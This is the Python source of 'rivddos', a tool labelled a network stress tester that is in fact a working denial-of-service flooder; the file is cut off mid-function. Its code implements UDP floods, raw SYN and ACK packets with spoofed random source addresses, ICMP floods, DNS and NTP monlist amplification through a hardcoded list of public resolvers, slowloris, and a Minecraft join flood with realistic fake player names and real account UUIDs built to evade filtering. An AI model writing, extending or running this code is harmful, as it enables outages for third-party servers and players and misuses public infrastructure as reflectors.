#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""rivddos v4.0 — single-file, stdlib-only network stress tester.

English UI, blue-purple neon palette, honest metrics.
Python 3.9+, Windows and Linux.

v4.0 — Minecraft join flood:
  * join flood rotates a deck of thousands of unique nicknames, never repeating
  * per-join UUID, and a real skin UUID pool with --skin-fetch
  * protocol-aware Login Start (UUID on 1.20.2+, key byte on 1.19.x)
  * held connections drain the socket so joins survive long enough to render

v3.1 over v3.0:
  * `mc` vector — Minecraft join flood, no root needed
  * auto-restart: when a run ends it starts again on its own
  * fast start: first packet in milliseconds, probe optional
  * sendmmsg auto on Linux, 8 MB send buffers, fleet of sockets
  * --bind multi-source, --hold, --runs, CDN detector
  * fixed: undefined RED, socket-recovery loop, drop accounting
"""
from __future__ import annotations

import argparse
import ctypes
import errno
import ipaddress
import json
import os
import random
import re
import selectors
import signal
import socket
import ssl
import struct
import sys
import time
import urllib.error
import urllib.request
import uuid
import multiprocessing as mp
from threading import Thread

VERSION = "4.0.0"
IS_WIN = os.name == "nt"
CORES = os.cpu_count() or 4
MTU = 1472
MAX_SIZE = 65507
SND_BUF = 8 << 20
RING_RAW = 512
RING_PORTS = 8192
RAW_VECTORS = ("syn", "ack", "icmp")
AMP_VECTORS = ("dns", "ntp")
L7_VECTORS = ("http", "https", "slowloris")
MC_VECTOR = "mc"
ALL_VECTORS = ("udp", "udp-all", "syn", "ack", "icmp", "dns", "ntp",
               "http", "https", "slowloris", MC_VECTOR)
UNREACH_CODES = {101, 110, 113, 10050, 10051, 10060, 10065}
PENDING_CODES = {0, errno.EINPROGRESS, errno.EALREADY, 10035, 10036, 10037}
PROBE_PORTS = (21, 22, 25, 53, 80, 110, 143, 443, 465, 587, 993, 995,
               11211, 19132, 25565, 3306, 3389, 3478, 5000, 5120,
               5432, 6379, 8080, 8443, 25575, 27015, 27017)
REFLECTORS = ("8.8.8.8", "8.8.4.4", "1.1.1.1", "1.0.0.1", "9.9.9.9",
              "149.112.112.112", "208.67.220.220", "208.67.222.220",
              "208.67.222.222", "8.26.56.26", "8.20.247.20", "64.6.64.6",
              "66.218.64.66", "66.218.64.74", "74.82.42.42",
              "84.200.69.80", "84.200.70.40", "156.154.70.1",
              "156.154.71.1", "195.130.130.130")
CDN_MARKS = ("cloudflare", "akamai", "fastly", "sucuri", "stackpath",
             "imperva", "incapsula", "ddos-guard", "bunnycdn", "cdn77")
CDN_NS = ("cloudflare.com", "akam.net", "fastly.net", "nsone.net",
          "dnsimple.com", "ddos-guard.net", "bunny.net")
UA_POOL = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
)
PATH_POOL = ("/", "/index.html", "/robots.txt", "/favicon.ico",
             "/api", "/status", "/login", "/admin", "/test", "/wp-admin")

# --- nickname material -------------------------------------------------
# Real people never pick "aaa123". These pools build names that look chosen:
# Word, Word+digits, xX_Word_Xx, MrWord, Word_TTV, _word_, Wordy, WordXx.

NICK_A = ("Shadow", "Frost", "Blaze", "Nova", "Pixel", "Craft", "Ender", "Sky",
          "Dark", "Iron", "Gold", "Silver", "Storm", "Ghost", "Void", "Neon",
          "Turbo", "Hyper", "Mega", "Ultra", "Swift", "Silent", "Wild", "Rapid",
          "Chrome", "Cobalt", "Amber", "Onyx", "Ivory", "Crimson", "Azure",
          "Lunar", "Solar", "Astro", "Cosmic", "Crystal", "Frozen", "Burning",
          "Broken", "Hidden", "Lucky", "Sneaky", "Sleepy", "Angry", "Happy",
          "Tiny", "Giant", "Iron", "Steel", "Copper", "Granite", "Basalt")
NICK_B = ("Wolf", "Fox", "Bear", "Hawk", "Owl", "Raven", "Lynx", "Drake",
          "Rider", "Hunter", "Slayer", "Miner", "Smith", "Blade", "Arrow",
          "Knight", "Mage", "Rogue", "Scout", "Pilot", "Nomad", "Drifter",
          "Walker", "Runner", "Jumper", "Sniper", "Tinker", "Warden", "Sage",
          "Bard", "Thief", "King", "Queen", "Prince", "Beast", "Dragon",
          "Phoenix", "Viper", "Cobra", "Falcon", "Tiger", "Panda", "Koala",
          "Shark", "Orca", "Crab", "Moth", "Bee", "Wasp", "Elk")
NICK_C = ("x", "Xx", "Mr", "Mrs", "Dr", "The", "Real", "Its", "Im", "Sir",
          "_", "xX", "TTV", "OG", "Not", "Just", "Only", "Yo")
NICK_D = ("y", "ie", "er", "o", "us", "ix", "ex", "ax", "on", "in", "ar",
          "en", "is", "um", "oo", "zz", "ck", "sh", "th", "ll", "_", "HD",
          "TV", "GG", "YT", "MC", "PvP", "X", "Z", "z", "69", "77", "99",
          "01", "00", "12", "21", "07", "13", "42", "360", "420", "1337")
NICK_SAFE = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_"

# --- known real UUIDs, so --skins on works without a fetch -------------
SKIN_SEED = (
    ("Notch", "069a79f4-44e9-4726-a5be-fca90e38aaf5"),
    ("jeb_", "853c80ef-3c37-49fd-aa49-938b674adae6"),
    ("Dinnerbone", "61699b2e-d327-4a01-9f1e-0ea8c3f06bc6"),
)
SKIN_CACHE = "rivddos_skins.json"
MOJANG_BATCH = "https://api.mojang.com/users/profiles/minecraft/"


class SkinBook:
    """A pool of real account UUIDs. Random UUIDs render as Steve; these do not."""

    def __init__(self, pool):
        self.pool = pool

    def __len__(self):
        return len(self.pool)

    def take(self):
        return self.pool[random.randrange(len(self.pool))]


BANNER = (
    "██████╗ ██╗██╗   ██╗██████╗ ██████╗  ██████╗ ███████╗",
    "██╔══██╗██║██║   ██║██╔══██╗██╔══██╗██╔═══██╗██╔════╝",
    "██████╔╝██║██║   ██║██║  ██║██║  ██║██║   ██║███████╗",
    "██╔══██╗██║╚██╗ ██╔╝██║  ██║██║  ██║██║   ██║╚════██║",
    "██║  ██║██║ ╚████╔╝ ██████╔╝██████╔╝╚██████╔╝███████║",
    "╚═╝  ╚═╝╚═╝  ╚═══╝  ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝",
)
TAGLINE = "rivddos v" + VERSION + " · single file · stdlib only · auto-restart"


class C:
    on = False


def c(text, code):
    return f"\033[{code}m{text}\033[0m" if C.on else str(text)


CYAN = "38;2;80;220;255"
BLUE = "38;2;60;140;255"
PURPLE = "38;2;170;80;255"
VIOLET = "38;2;210;130;255"
RED = "38;2;255;95;140"
DIM = "2"
BOLD = "1"


def setup_color(force_off=False):
    C.on = (not force_off) and sys.stdout.isatty() \
        and not os.environ.get("NO_COLOR")
    if C.on and IS_WIN:
        try:
            k = ctypes.windll.kernel32
            h = k.GetStdHandle(-11)
            mode = ctypes.c_uint32()
            if k.GetConsoleMode(h, ctypes.byref(mode)):
                k.SetConsoleMode(h, mode.value | 0x0004)
        except (OSError, AttributeError):
            C.on = False


def set_title(title):
    try:
        if IS_WIN:
            ctypes.windll.kernel32.SetConsoleTitleW(title)
        else:
            sys.stdout.write(f"\033]0;{title}\033\\")
            sys.stdout.flush()
    except (OSError, AttributeError):
        pass


def cursor_hide():
    if C.on:
        sys.stdout.write("\033[?25l")
        sys.stdout.flush()


def cursor_show():
    if C.on:
        sys.stdout.write("\033[?25h")
        sys.stdout.flush()


def banner():
    n = max(len(l) for l in BANNER)
    c1, c2 = (0, 180, 255), (170, 60, 255)
    print()
    for line in BANNER:
        if not C.on:
            print(line)
            continue
        out = []
        for i, ch in enumerate(line):
            if ch == " ":
                out.append(" ")
                continue
            t = i / max(n - 1, 1)
            r = int(c1[0] + (c2[0] - c1[0]) * t)
            g = int(c1[1] + (c2[1] - c1[1]) * t)
            b = int(c1[2] + (c2[2] - c1[2]) * t)
            out.append(f"\033[38;2;{r};{g};{b}m{ch}")
        print("".join(out) + "\033[0m")
    print(c(TAGLINE, DIM))
    print()


def ask(prompt, default=""):
    try:
        v = input(prompt).strip()
    except EOFError:
        return default
    return v if v != "" else default


def ask_int(prompt, default, lo, hi):
    v = ask(prompt, default=str(default))
    try:
        n = int(v)
    except ValueError:
        return default
    return max(lo, min(hi, n))


def fmt(n):
    if n >= 1000000:
        return f"{n / 1000000:.2f}M"
    if n >= 1000:
        return f"{n / 1000:.1f}k"
    return str(n)


PORT_LEGEND = (
    "  22 ssh · 25 smtp · 53 dns · 80 http · 443 https · 123 ntp\n"
    "  3306 mysql · 3389 rdp · 5120 minecraft(custom) · 5432 postgres\n"
    "  6379 redis · 8080 alt-http · 11211 memcached · 19132 bedrock(udp)\n"
    "  25565 minecraft-java · 27015 goldsrc · 27017 mongo · 3478 stun(udp)"
)

HELP_PANEL = (
    "  ── VECTORS ─────────────────────────────────────────────\n"
    "  mc         L7   Minecraft join flood — best on any MC server\n"
    "  udp        L4   open UDP port, or a home address (all closed)\n"
    "  udp-all    L4   random port per packet — NAT table pressure\n"
    "  syn        L4*  TCP SYN — Java Minecraft, open TCP service\n"
    "  ack        L4*  TCP ACK — around a stateful firewall\n"
    "  icmp       L3*  echo — pressure the host's reply path\n"
    "  dns        AMP  DNS reflectors (:53)\n"
    "  ntp        AMP  NTP monlist (:123)\n"
    "  http       L7   the server's working path, open 80/8080\n"
    "  https      L7   same over 443/8443, with TLS\n"
    "  slowloris  L7   held connections — for few-thread servers\n"
    "  (* needs root / Administrator)\n"
    + PORT_LEGEND
)


def suggest_vector(port):
    if port == 25565:
        return MC_VECTOR
    if port in (80, 443, 8080, 8443):
        return "http"
    if port in (27015, 3478, 11211, 19132, 5000, 25575):
        return "udp"
    if port in (22, 3306, 6379, 3389, 5432, 27017, 5120):
        return "syn"
    return "udp"


def clear_lines(n):
    if C.on:
        sys.stdout.write(f"\033[{n}A\033[J")
        sys.stdout.flush()


def is_ip(s):
    try:
        ipaddress.ip_address(s)
        return True
    except ValueError:
        return False


# ---------------------------------------------------------------- nicknames

class NameDeck:
    """Rotates a large shuffled deck of unique nicknames.

    A name is never reused until the deck is empty; then it reshuffles fresh
    with new random digits. Thousands of distinct joins, no repeats.
    """

    STYLES = (0, 1, 2, 3, 4, 5, 6, 7, 8)

    def __init__(self, size, min_len=6, max_len=16, seed=0):
        self.size = max(8, size)
        self.min_len = min_len
        self.max_len = max(min_len + 1, max_len)
        self.rng = random.Random(seed)
        self.seen = set()
        self.deck = []
        self.build()

    def _raw(self):
        r = self.rng
        style = r.choice(self.STYLES)
        d = lambda: r.choice(NICK_D)  # noqa: E731
        if style == 0:
            n = r.choice(NICK_A) + r.choice(NICK_B)
        elif style == 1:
            n = r.choice(NICK_A) + r.choice(NICK_B) + d()
        elif style == 2:
            n = "xX_" + r.choice(NICK_A) + d() + "_Xx"
        elif style == 3:
            n = r.choice(NICK_C) + r.choice(NICK_A) + r.choice(NICK_B)
        elif style == 4:
            n = r.choice(NICK_B) + "_" + r.choice(NICK_A) + d()
        elif style == 5:
            n = "_" + r.choice(NICK_A).lower() + r.choice(NICK_B).lower() + "_"
        elif style == 6:
            n = r.choice(NICK_A) + r.choice(NICK_D) + r.choice(NICK_D)
        elif style == 7:
            n = r.choice(NICK_A) + "y" + r.choice(NICK_D)
        else:
            n = r.choice(NICK_B) + r.choice(NICK_A) + d() + d()
        n = "".join(ch for ch in n if ch in NICK_SAFE)
        while len(n) < self.min_len:
            n += r.choice(NICK_SAFE)
        return n[:self.max_len]

    def _make(self):
        for _ in range(12):
            n = self._raw()
            if n not in self.seen:
                self.seen.add(n)
                return n
        base = self._raw()[:self.max_len - 4]
        n = base + str(self.rng.randint(1000, 9999))
        while n in self.seen:
            n = base + str(self.rng.randint(1000, 9999))
        self.seen.add(n)
        return n

    def build(self):
        self.deck = [self._make() for _ in range(self.size)]
        self.rng.shuffle(self.deck)

    def take(self):
        if not self.deck:
            self.build()
        return self.deck.pop()


def make_uuid():
    return uuid.uuid4().bytes


# ---------------------------------------------------------------- skin pool

def load_skins(enabled):
    """Seed first, cache on top. Cache is a plain list of UUID strings."""
    pool = []
    for _name, sid in SKIN_SEED:
        try:
            pool.append(uuid.UUID(sid).bytes)
        except ValueError:
            pass
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), SKIN_CACHE)
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as fh:
                for sid in json.load(fh):
                    try:
                        pool.append(uuid.UUID(sid).bytes)
                    except ValueError:
                        pass
        except (OSError, ValueError):
            pass
    if not enabled:
        return SkinBook([])
    return SkinBook(pool)


def _mojang_lookup(names, timeout=4.0):
    """One POST resolves up to 10 names. Returns [(name, uuid)] that exist."""
    body = json.dumps(list(names)).encode()
    req = urllib.request.Request(
        MOJANG_BATCH, data=body, method="POST",
        headers={"Content-Type": "application/json",
                 "User-Agent": "rivddos/" + VERSION})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        rows = json.loads(resp.read().decode("utf-8", "ignore"))
    out = []
    for row in rows or []:
        n, i = row.get("name"), row.get("id")
        if not n or not i:
            continue
        try:
            out.append((n, str(uuid.UUID(i))))
        except ValueError:
            continue
    return out


def fetch_skins(want, quiet=False):
    """Grow the cache by resolving candidate names against Mojang.

    Random names mostly do not exist, so the hit rate is low — a big pool is
    an hour-long one-off, then every later run is offline and instant.
    """
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), SKIN_CACHE)
    have = []
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as fh:
                have = [s for s in json.load(fh) if isinstance(s, str)]
        except (OSError, ValueError):
            have = []
    known = {s.lower() for s in have}
    deck = NameDeck(4000, seed=random.randrange(1 << 30))
    got = 0
    tossed = 0
    fails = 0
    print(c(" fetching %d real skin UUIDs (Ctrl+C keeps what landed)…" % want,
            DIM))
    try:
        while got < want and fails < 12:
            batch = [deck.take() for _ in range(10)]
            try:
                rows = _mojang_lookup(batch)
                fails = 0
            except (urllib.error.URLError, OSError, ValueError):
                fails += 1
                time.sleep(1.5)
                continue
            tossed += len(batch)
            for _n, sid in rows:
                if sid.lower() in known:
                    continue
                known.add(sid.lower())
                have.append(sid)
                got += 1
            if not quiet and got and got % 50 < 10:
                print(c("  %d/%d  (tried %d names)" % (got, want, tossed), DIM))
            time.sleep(0.12)
    except KeyboardInterrupt:
        pass
    try:
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(have, fh)
    except OSError as e:
        print(c("  cache write failed: %s" % e, CYAN))
        return len(have)
    print(c("  skins cached: %d (from %d names) -> %s" % (len(have), tossed,
                                                          SKIN_CACHE), CYAN))
    return len(have)


# ---------------------------------------------------------------- target

class Target:
    def __init__(self):
        self.addr = None
        self.addr6 = None
        self.family = socket.AF_INET
        self.port = None
        self.host = None
        self.is_host = False
        self.addrs = None
        self.label = ""


def parse_target(raw):
    t = Target()
    raw = raw.strip().strip('"').strip("'")
    if not raw:
        return None
    if "/" in raw and not raw.startswith("["):
        try:
            net = ipaddress.ip_network(raw, strict=False)
        except ValueError:
            return None
        if net.num_addresses > 4096:
            print(c(" CIDR too large (max 4096 addresses).", CYAN))
            return None
        t.addrs = [str(x) for x in list(net.hosts())[:4096]]
        if not t.addrs:
            t.addrs = [str(net.network_address)]
        t.addr = t.addrs[0]
        t.family = socket.AF_INET6 if net.version == 6 else socket.AF_INET
        t.label = raw
        return t
    m = re.match(r"^\[(.+)\](?::(\d+))?$", raw)
    if m:
        ip, p = m.group(1), m.group(2)
        if not is_ip(ip):
            return None
        t.addr = ip
        t.addr6 = ip
        t.family = socket.AF_INET6
        t.port = int(p) if p else None
        t.label = ip + (":" + p if p else "")
        return t
    if raw.count(":") == 1:
        h, p = raw.rsplit(":", 1)
        if p.isdigit():
            t.port = int(p)
            raw = h
    if is_ip(raw):
        if ":" in raw:
            t.addr6 = raw
            t.family = socket.AF_INET6
        t.addr = raw
        t.label = raw
        return t
    t.host = raw
    t.is_host = True
    t.label = raw
    return t


def resolve(t):
    if t.addr:
        return True
    infos = None
    for fam in (socket.AF_INET, socket.AF_INET6):
        try:
            infos = socket.getaddrinfo(t.host, 0, fam, socket.SOCK_STREAM)
        except socket.gaierror:
            continue
        if infos:
            break
    if not infos:
        print(c(" hostname cannot be resolved: " + t.host, CYAN))
        return False
    t.addr = infos[0][4][0]
    t.family = infos[0][0]
    if t.family == socket.AF_INET6:
        t.addr6 = t.addr
    print(c(f"  {t.host} -> {t.addr}", DIM))
    return True


def _resolvers():
    try:
        with open("/etc/resolv.conf") as fh:
            for line in fh:
                if line.startswith("nameserver "):
                    return [line.split()[1]]
    except OSError:
        pass
    return ["8.8.8.8", "1.1.1.1"]


def _dns_read_name(buf, pos):
    labels = []
    jumped_to = None
    n = len(buf)
    while pos < n:
        b = buf[pos]
        if b & 0xC0:
            if jumped_to is None:
                jumped_to = pos + 2
            if pos + 1 >= n:
                return None
            pos = (b & 0x3F) | (buf[pos + 1] << 8)
            continue
        if b == 0:
            break
        labels.append(buf[pos + 1:pos + 1 + b].decode("latin1"))
        pos += 1 + b
    if jumped_to is not None:
        return ".".join(labels), jumped_to
    return ".".join(labels), pos + 1


def _dns_query(name, qtype, timeout=1.2):
    tid = random.randint(0, 65535)
    qname = b"".join(bytes([len(p)]) + p.encode("latin1")
                     for p in name.split(".")) + b"\x00"
    pkt = struct.pack("!HHHHHH", tid, 0x0100, 1, 0, 0, 0) + qname \
        + struct.pack("!HH", qtype, 1)
    for r in _resolvers():
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
        try:
            s.sendto(pkt, (r, 53))
            data = s.recvfrom(4096)[0]
        except OSError:
            s.close()
            continue
        s.close()
        if len(data) < 12:
            continue
        _tid, _flags, qd, an, _ns, _ar = struct.unpack("!HHHHHH", data[:12])
        if _tid != tid or an == 0:
            continue
        answers = []
        pos = 12
        for _ in range(qd):
            got = _dns_read_name(data, pos)
            pos = got[1] if got else len(data)
            pos += 4
        for _ in range(an):
            got = _dns_read_name(data, pos)
            pos = got[1] if got else len(data)
            if pos + 10 > len(data):
                break
            rtype, _rclass, _ttl, rdlen = struct.unpack("!HHIH",
                                                        data[pos:pos + 10])
            pos += 10
            rdata = data[pos:pos + rdlen]
            pos += rdlen
            if rtype == qtype:
                answers.append(rdata)
        if answers:
            return answers
    return None


def lookup_srv(host):
    for qname in (f"_minecraft._tcp.{host}", f"_minecraft._udp.{host}"):
        res = _dns_query(qname, 33)
        if not res:
            continue
        rdata = res[0]
        if len(rdata) < 12:
            continue
        _pri, port, _w = struct.unpack("!HHH", rdata[:6])
        got = _dns_read_name(rdata, 6)
        if not got or not got[0]:
            continue
        print(c(f"  SRV: {qname} -> {got[0]}:{port}", CYAN))
        return got[0], port
    return None


def cdn_check(host, port=80):
    if not host:
        return False
    for ns in _dns_query(host, 2) or []:
        try:
            text = ns.decode("latin1", "ignore").lower()
        except (UnicodeDecodeError, AttributeError):
            continue
        for mark in CDN_NS:
            if mark in text:
                print(c(f"  CDN: nameservers point at {mark}", VIOLET))
                return True
    try:
        s = socket.create_connection((host, port), timeout=1.2)
        s.settimeout(1.2)
        s.sendall(("HEAD / HTTP/1.1\r\nHost: %s\r\n"
                   "User-Agent: rivddos\r\nConnection: close\r\n\r\n"
                   % host).encode())
        head = s.recv(1024).decode("latin1", "ignore").lower()
        s.close()
    except OSError:
        return False
    for mark in CDN_MARKS:
        if ("server: " + mark) in head or ("cf-ray" in head and mark == "cloudflare"):
            print(c(f"  CDN: HTTP header says {mark}", VIOLET))
            return True
    return False


def probe_ports(addr, ports, timeout=0.35):
    results = {}

    def hit(p):
        try:
            s = socket.create_connection((addr, p), timeout=timeout)
            s.close()
            results[p] = True
        except OSError:
            results[p] = False

    threads = [Thread(target=hit, args=(p,), daemon=True) for p in ports]
    for th in threads:
        th.start()
    for th in threads:
        th.join(timeout=timeout + 1.0)
    return results


def run_probe(t, user_port, timeout=0.3):
    addr = t.addr or t.host
    ports = list(PROBE_PORTS)
    if user_port and user_port not in ports:
        ports.append(user_port)
    print(c(" probe (0.3 s per port, parallel)…", DIM))
    res = probe_ports(addr, ports, timeout)
    open_p = [p for p in ports if res.get(p)]
    if open_p:
        print(c("  open: " + ", ".join(map(str, open_p)), CYAN))
    else:
        print(c("  no open ports — everything is closed", CYAN))
    return open_p


# ---------------------------------------------------------------- packets

def _cksum(data):
    if len(data) % 2:
        data += b"\x00"
    s = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return (~s) & 0xFFFF


def build_tcp_pkt(dst, dport, flags):
    sport = random.randint(1024, 65535)
    seq = random.getrandbits(32)
    ack = random.getrandbits(32) if flags & 0x10 else 0
    d = socket.inet_aton(dst)
    s = socket.inet_aton("%d.%d.%d.%d" % (
        random.randint(1, 254), random.randint(0, 255),
        random.randint(0, 255), random.randint(1, 254)))
    tcp = struct.pack("!HHLLBBHHH", sport, dport, seq, ack,
                      5 << 4, flags, 65535, 0, 0)
    ck = _cksum(s + d + struct.pack("!BBH", 0, 6, len(tcp)) + tcp)
    tcp = struct.pack("!HHLLBBHHH", sport, dport, seq, ack,
                      5 << 4, flags, 65535, ck, 0)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, len(tcp) + 20,
                     random.randint(0, 65535), 0, 64, 6, 0, s, d)
    return ip + tcp


def build_icmp(dst, plen):
    pid = os.getpid() & 0xFFFF
    seq = random.randint(0, 65535)
    pay = os.urandom(max(8, min(plen - 8, 512)))
    hdr = struct.pack("!BBHHH", 8, 0, 0, pid, seq)
    ck = _cksum(hdr + pay)
    return struct.pack("!BBHHH", 8, 0, ck, pid, seq) + pay


def build_dns_query():
    parts = [str(random.randint(10000, 99999))]
    for _ in range(random.randint(1, 3)):
        parts.append("".join(random.choices(
            "abcdefghijklmnopqrstuvwxyz0123456789",
            k=random.randint(3, 10))))
    parts.append(random.choice(("com", "net", "org", "io", "ge")))
    qname = b"".join(bytes([len(p)]) + p.encode()
                     for p in ".".join(parts).split(".")) + b"\x00"
    return struct.pack("!HHHHHH", random.randint(0, 65535), 0x0100, 1, 0, 0, 0) \
        + qname + struct.pack("!HH", 255, 1)


def build_raw_ring(vector, dst, port, size):
    if vector == "syn":
        return [build_tcp_pkt(dst, port, 0x02) for _ in range(RING_RAW)]
    if vector == "ack":
        return [build_tcp_pkt(dst, port, 0x10) for _ in range(RING_RAW)]
    if vector == "icmp":
        return [build_icmp(dst, size) for _ in range(RING_RAW)]
    return None


def build_amp_ring(vector, amp_target):
    ntp = b"\x17\x00\x03\x2a" + b"\x00" * 228
    ring = []
    for _ in range(RING_RAW):
        if vector == "dns":
            dst, port = (amp_target, 53) if amp_target \
                else (random.choice(REFLECTORS), 53)
            ring.append((build_dns_query(), dst, port))
        else:
            dst, port = (amp_target, 123) if amp_target \
                else (random.choice(REFLECTORS), 123)
            ring.append((ntp, dst, port))
    return ring


def _varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out += bytes([b | 0x80])
        else:
            return out + bytes([b])


def _prefixed(data):
    return _varint(len(data)) + data


def _mc_string(s):
    return _prefixed(s.encode("utf-8"))


def build_mc_join(host, port, name, uid, proto):
    """Handshake(state=2) + Login Start.

    The Login Start layout changed: 1.20.2+ (764) carries the UUID, 1.19-1.19.2
    carries a profile-key flag byte, earlier versions carry the name only.
    """
    hs = _varint(0) + _varint(proto) + _mc_string(host) \
        + struct.pack("!H", port & 0xFFFF) + _varint(2)
    body = _mc_string(name)
    if uid is not None and proto >= 764:
        body += uid
    elif uid is not None and 759 <= proto <= 760:
        body += b"\x00"
    return _prefixed(hs) + _prefixed(_varint(0) + body)


def kernel_tx_drops():
    if not IS_WIN:
        try:
            ip_od = udp_sb = 0
            with open("/proc/net/snmp") as fh:
                for line in fh:
                    f = line.split()
                    if not f:
                        continue
                    if f[0] == "Ip:" and len(f) > 11:
                        try:
                            ip_od = int(f[11])
                        except ValueError:
                            pass
                    elif f[0] == "Udp:" and len(f) > 6:
                        try:
                            udp_sb = int(f[6])
                        except ValueError:
                            pass
            return ip_od + udp_sb
        except OSError:
            return None
    try:
        iphlpapi = ctypes.windll.iphlpapi
        buf = (ctypes.c_byte * 65536)()
        if iphlpapi.GetIpStatistics(ctypes.byref(buf)) != 0:
            return None
        n = ctypes.c_uint32.from_buffer(buf, 0).value
        total = 0
        for i in range(min(n, 8)):
            total += ctypes.c_uint32.from_buffer(buf, 4 + i * 144 + 136).value
        return total
    except (OSError, AttributeError):
        return None


def raw_available():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        s.close()
        return True
    except OSError:
        return False


class _Iovec(ctypes.Structure):
    _fields_ = [("iov_base", ctypes.c_void_p), ("iov_len", ctypes.c_size_t)]


class _MsgHdr(ctypes.Structure):
    _fields_ = [("msg_name", ctypes.c_void_p), ("msg_namelen", ctypes.c_int),
                ("msg_iov", ctypes.c_void_p), ("msg_iovlen", ctypes.c_size_t),
                ("msg_control", ctypes.c_void_p),
                ("msg_controllen", ctypes.c_size_t), ("msg_flags", ctypes.c_uint)]


class _MMsgHdr(ctypes.Structure):
    _fields_ = [("msg_hdr", _MsgHdr), ("msg_len", ctypes.c_uint)]


def make_mmsg():
    if IS_WIN or not sys.platform.startswith("linux"):
        return None
    try:
        lib = ctypes.CDLL("libc.so.6", use_errno=True)
        if not hasattr(lib, "sendmmsg"):
            return None
        return lib
    except OSError:
        return None


class MMsg:
    """Reusable sendmmsg batch — built once, then reused per worker."""

    def __init__(self, lib, payload, sa16, count=64):
        self.lib = lib
        self.count = count
        self.payload = ctypes.create_string_buffer(payload, len(payload))
        self.sa = (ctypes.c_char * 16).from_buffer_copy(sa16)
        self.iovecs = (_Iovec * count)()
        self.msgs = (_MMsgHdr * count)()
        for i in range(count):
            self.iovecs[i] = _Iovec(ctypes.cast(self.payload, ctypes.c_void_p),
                                    len(payload))
            m = self.msgs[i].msg_hdr
            m.msg_name = ctypes.cast(self.sa, ctypes.c_void_p)
            m.msg_namelen = 16
            m.msg_iov = ctypes.cast(self.iovecs, ctypes.c_void_p)
            m.msg_iovlen = 1
            m.msg_control = None
            m.msg_controllen = 0
            m.msg_flags = 0
            self.msgs[i].msg_len = 0

    def send(self, fd):
        return self.lib.sendmmsg(fd, self.msgs, self.count, 0)


def _new_socket(vector, bind=None):
    if vector in ("syn", "ack"):
        sk = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        sk.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    elif vector == "icmp":
        sk = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    else:
        sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
        sk.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, SND_BUF)
        if IS_WIN:
            try:
                sk.ioctl(0x80046D32, bytes(4))
            except (OSError, AttributeError):
                pass
        if bind:
            try:
                sk.bind((bind, 0))
            except OSError:
                pass
    sk.setblocking(False)
    return sk


def worker_l4(spec, counters, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    (addr, vector, size, streams, kpps, seed, payload, port_ring, ring,
     mode, dst_port, mmsg_on, binds) = spec
    random.seed(seed)
    ok = ref = un = drop = err = 0
    last_flush = time.monotonic()
    connected = (vector == "udp" and mode == "plain" and port_ring is None
                 and bool(dst_port))

    def flush():
        nonlocal ok, ref, un, drop, err, last_flush
        if ok or ref or un or drop or err:
            with counters[0].get_lock():
                counters[0].value += ok
                counters[1].value += ref
                counters[2].value += un
                counters[3].value += drop
                counters[4].value += err
                counters[5].value += ok * size
            ok = ref = un = drop = err = 0
            last_flush = time.monotonic()

    socks = []
    for i in range(streams):
        b = binds[i % len(binds)] if binds else None
        try:
            sk = _new_socket(vector, b)
            if connected:
                try:
                    sk.connect((addr, dst_port))
                except OSError:
                    connected = False
            socks.append(sk)
        except OSError:
            pass
    if not socks:
        stop.value = True
        return

    batch = None
    if mmsg_on:
        lib = make_mmsg()
        if lib:
            sa16 = struct.pack("!HH4s8x", socket.AF_INET, dst_port,
                               socket.inet_aton(addr))
            try:
                batch = MMsg(lib, payload, sa16)
            except (OSError, ValueError):
                batch = None

    cursor = 0
    cap_t = time.monotonic()
    cap_sent = 0

    while not stop.value:
        for i, sk in enumerate(socks):
            if batch is not None and connected:
                try:
                    n = batch.send(sk.fileno())
                except OSError:
                    batch = None
                    continue
                if n > 0:
                    ok += n
                    cap_sent += n
                    continue
            try:
                if mode == "plain":
                    if connected:
                        sk.send(payload)
                    elif port_ring is None:
                        sk.sendto(payload, (addr, dst_port or 1))
                    else:
                        sk.sendto(payload, (addr, port_ring[cursor % RING_PORTS]))
                        cursor += 1
                elif mode == "raw":
                    sk.sendto(ring[cursor % len(ring)], (addr, 0))
                    cursor += 1
                else:
                    pkt, a, p = ring[cursor % len(ring)]
                    cursor += 1
                    sk.sendto(pkt, (a, p))
                ok += 1
                cap_sent += 1
            except BlockingIOError:
                drop += 1
            except (ConnectionRefusedError, ConnectionResetError):
                ref += 1
            except OSError as e:
                code = getattr(e, "winerror", None) or e.errno
                if code in UNREACH_CODES:
                    un += 1
                else:
                    err += 1
                    try:
                        socks[i] = _new_socket(
                            vector, binds[i % len(binds)] if binds else None)
                    except OSError:
                        pass
        if ok + ref + un + drop + err >= 8192 \
                or time.monotonic() - last_flush >= 0.25:
            flush()
        if kpps:
